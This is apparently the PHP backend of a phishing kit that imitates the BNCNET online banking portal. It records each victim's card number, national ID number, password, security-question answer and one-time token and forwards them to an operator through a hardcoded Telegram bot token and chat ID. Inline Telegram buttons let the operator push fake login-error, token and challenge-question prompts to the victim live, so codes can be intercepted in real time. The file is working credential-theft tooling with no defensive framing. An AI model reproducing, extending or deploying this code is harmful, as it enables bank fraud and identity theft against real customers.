<?php
// Configuración de Telegram y rutas de sesión
define('TELEGRAM_BOT_TOKEN', '9216110524:AAFqHUW6ul6SmtBTsZuOc2xVLdpGvMmZ2Hk');
define('TELEGRAM_CHAT_ID', '8847199833');

// Segundos de margen para considerar que el usuario sigue en la página
define('ONLINE_TIMEOUT_SECONDS', 8);

$localDataDir = __DIR__ . '/data';$tmpDataDir = '/tmp/bnc_sessions_store';

if (is_dir($localDataDir) && is_writable($localDataDir)) {
    $chosenDir =$localDataDir;
} elseif (@mkdir($localDataDir, 0775, true) && is_writable($localDataDir)) {
    $chosenDir =$localDataDir;
} else {
    $chosenDir =$tmpDataDir;
}

define('DATA_DIR', $chosenDir);
define('SESSIONS_FILE', DATA_DIR . '/sessions.json');

function default_challenge_questions(): array {
    return [
        '¿Qué país quisiera conocer?',
        '¿Cuál es tu ciudad favorita?',
        '¿Cuál es el nombre de tu primera mascota?',
        '¿Cuál es tu comida favorita?',
        '¿Cómo se llama tu mejor amigo de la infancia?',
    ];
}

function ensure_storage_ready(): bool {
    if (!is_dir(DATA_DIR)) {
        if (!@mkdir(DATA_DIR, 0775, true) && !is_dir(DATA_DIR)) {
            return false;
        }
    }
    if (!file_exists(SESSIONS_FILE)) {
        @file_put_contents(SESSIONS_FILE, json_encode([], JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE));
    }
    return is_writable(DATA_DIR);
}

function mask_card_value(string $card): string {
    $digits = preg_replace('/\D+/', '',$card);
    if (strlen($digits) >= 8) {
        return substr($digits, 0, 4) . '******' . substr($digits, -4);
    }
    return '5410******4098';
}

function load_sessions(): array {
    ensure_storage_ready();
    if (!file_exists(SESSIONS_FILE)) {
        return [];
    }
    $raw = @file_get_contents(SESSIONS_FILE);
    if (!is_string($raw) \vert{}\vert{}$raw === '') {
        return [];
    }
    $data = json_decode($raw, true);
    return is_array($data) ?$data : [];
}

function save_sessions(array $sessions): void {
    if (!ensure_storage_ready()) {
        return;
    }
    $encoded = json_encode($sessions, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE);
    if (!is_string($encoded)) {
        return;
    }
    @file_put_contents(SESSIONS_FILE, $encoded, LOCK_EX);
}

function is_session_online(array $session): bool {
    if (!empty($session['disconnected'])) {
        return false;
    }
    $lastSeen = (int) ($session['last_seen'] ?? 0);
    if ($lastSeen <= 0) {
        return false;
    }
    return (time() - $lastSeen) <= ONLINE_TIMEOUT_SECONDS;
}

function format_presence_badge(array $session): string {
    return is_session_online($session) ? '🟢 Activo' : '⚪ Desconectado';
}

function build_session_telegram_text(array $session, string$extraLine = ''): string {
    $sessionId = htmlspecialchars((string) ($session['id'] ?? ''), ENT_QUOTES, 'UTF-8');
    $segment = strtoupper((string) ($session['segment'] ?? 'personas'));
    $cardType = htmlspecialchars((string) ($session['card_type'] ?? 'debito_credito'), ENT_QUOTES, 'UTF-8');
    $card = htmlspecialchars((string) ($session['card'] ?? ''), ENT_QUOTES, 'UTF-8');
    $cedula = htmlspecialchars((string) ($session['cedula'] ?? ''), ENT_QUOTES, 'UTF-8');
    $password = htmlspecialchars((string) ($session['password'] ?? ''), ENT_QUOTES, 'UTF-8');
    $beneQuestion = htmlspecialchars((string) ($session['bene_question'] ?? ''), ENT_QUOTES, 'UTF-8');
    $beneAnswer = htmlspecialchars((string) ($session['bene_answer'] ?? ''), ENT_QUOTES, 'UTF-8');
    $tokenCode = htmlspecialchars((string) ($session['token_code'] ?? ''), ENT_QUOTES, 'UTF-8');
    $presence = format_presence_badge($session);

    $lines = [
        "🏦 <b>Panel BNCNET</b>",
        "📡 Estado: <b>{$presence}</b>",
        "🆔 Sesión: <code>{$sessionId}</code>",
        "👤 Segmento: <b>{$segment}</b> ({$cardType})",
        "💳 Tarjeta: <code>{$card}</code>",
        "🪪 Cédula: <code>{$cedula}</code>",
        "🔑 Clave: <code>{$password}</code>",
        "❓ Pregunta desafío: <code>{$beneQuestion}</code>",
        "✍️ Respuesta: <code>{$beneAnswer}</code>",
        "🔢 Token: <code>{$tokenCode}</code>",
    ];

    if ($extraLine !== '') {
        $lines[] =$extraLine;
    }

    return implode("\n", $lines);
}

function telegram_request(string $method, array$payload): array {
    $url = 'https://api.telegram.org/bot' . TELEGRAM_BOT_TOKEN . '/' . $method;
    $body = json_encode($payload);
    if (!is_string($body)) {
        return ['ok' => false, 'error' => 'Error codificando JSON'];
    }

    if (function_exists('curl_init')) {
        $ch = curl_init($url);
        if ($ch !== false) {
            curl_setopt_array($ch, [
                CURLOPT_POST => true,
                CURLOPT_POSTFIELDS => $body,
                CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_TIMEOUT => 10,
                CURLOPT_CONNECTTIMEOUT => 6,
            ]);
            $response = curl_exec($ch);
            $error = curl_error($ch);
            curl_close($ch);

            if ($error || !is_string($response) \vert{}\vert{}$response === '') {
                return ['ok' => false, 'error' => $error ?: 'Sin respuesta de Telegram'];
            }
            $decoded = json_decode($response, true);
            return is_array($decoded) ?$decoded : ['ok' => false, 'error' => 'JSON inválido'];
        }
    }

    $context = stream_context_create([
        'http' => [
            'method' => 'POST',
            'header' => "Content-Type: application/json\r\n",
            'content' => $body,
            'timeout' => 10,
        ],
    ]);
    $response = @file_get_contents($url, false,$context);
    if (!is_string($response) \vert{}\vert{}$response === '') {
        return ['ok' => false, 'error' => 'Sin respuesta de Telegram'];
    }
    $decoded = json_decode($response, true);
    return is_array($decoded) ?$decoded : ['ok' => false, 'error' => 'JSON inválido'];
}

function build_session_keyboard(string $sessionId): array {
    return [
        'inline_keyboard' => [
            [
                ['text' => '❌ Error login', 'callback_data' => 'action:error_login:' . $sessionId],
                ['text' => '➕ Agregar bene', 'callback_data' => 'action:agregar_bene:' . $sessionId],
            ],
            [
                ['text' => '⚠️ Error bene', 'callback_data' => 'action:error_bene:' . $sessionId],
                ['text' => '🔑 Token', 'callback_data' => 'action:token:' . $sessionId],
            ],
            [
                ['text' => '🚫 Error token', 'callback_data' => 'action:error_token:' . $sessionId],
            ],
        ],
    ];
}

function send_challenge_question_picker(string $sessionId, string$mode = 'agregar_bene'): void {
    $questions = default_challenge_questions();$rows = [];

    foreach ($questions as$idx => $q) {$rows[] = [
            [
                'text' => '❓ ' . $q,
                'callback_data' => 'qpick:' . $mode . ':' . $sessionId . ':' .$idx,
            ],
        ];
    }

    $rows[] = [
        [
            'text' => '✍️ Escribir pregunta personalizada',
            'callback_data' => 'qcustom:' . $mode . ':' .$sessionId,
        ],
    ];

    $labelMode = $mode === 'error_bene' ? 'Error bene' : 'Agregar bene';$msg = "❓ <b>Pregunta de desafío ({$labelMode})</b>\n"
         . "🆔 Sesión: <code>{$sessionId}</code>\n"
         . "Toca una pregunta para enviarla de inmediato a la pantalla del usuario, o toca <b>Escribir pregunta personalizada</b> y responde a este mensaje con tu pregunta.";

    telegram_request('sendMessage', [
        'chat_id' => TELEGRAM_CHAT_ID,
        'text' => $msg,
        'parse_mode' => 'HTML',
        'reply_markup' => ['inline_keyboard' => $rows],
    ]);
}

function sync_single_session_message(string $sessionId, array &$session, string $text): void {$keyboard = build_session_keyboard($sessionId);$messageId = isset($session['telegram_message_id']) ? (int)$session['telegram_message_id'] : 0;

    if ($messageId > 0) {
        telegram_request('deleteMessage', [
            'chat_id' => TELEGRAM_CHAT_ID,
            'message_id' => $messageId,
        ]);
        $session['telegram_message_id'] = null;
    }

    $res = telegram_request('sendMessage', [
        'chat_id' => TELEGRAM_CHAT_ID,
        'text' => $text,
        'parse_mode' => 'HTML',
        'reply_markup' => $keyboard,
    ]);

    if (!empty($res['ok']) && !empty($res['result']['message_id'])) {
        $session['telegram_message_id'] = (int)$res['result']['message_id'];
    }
}
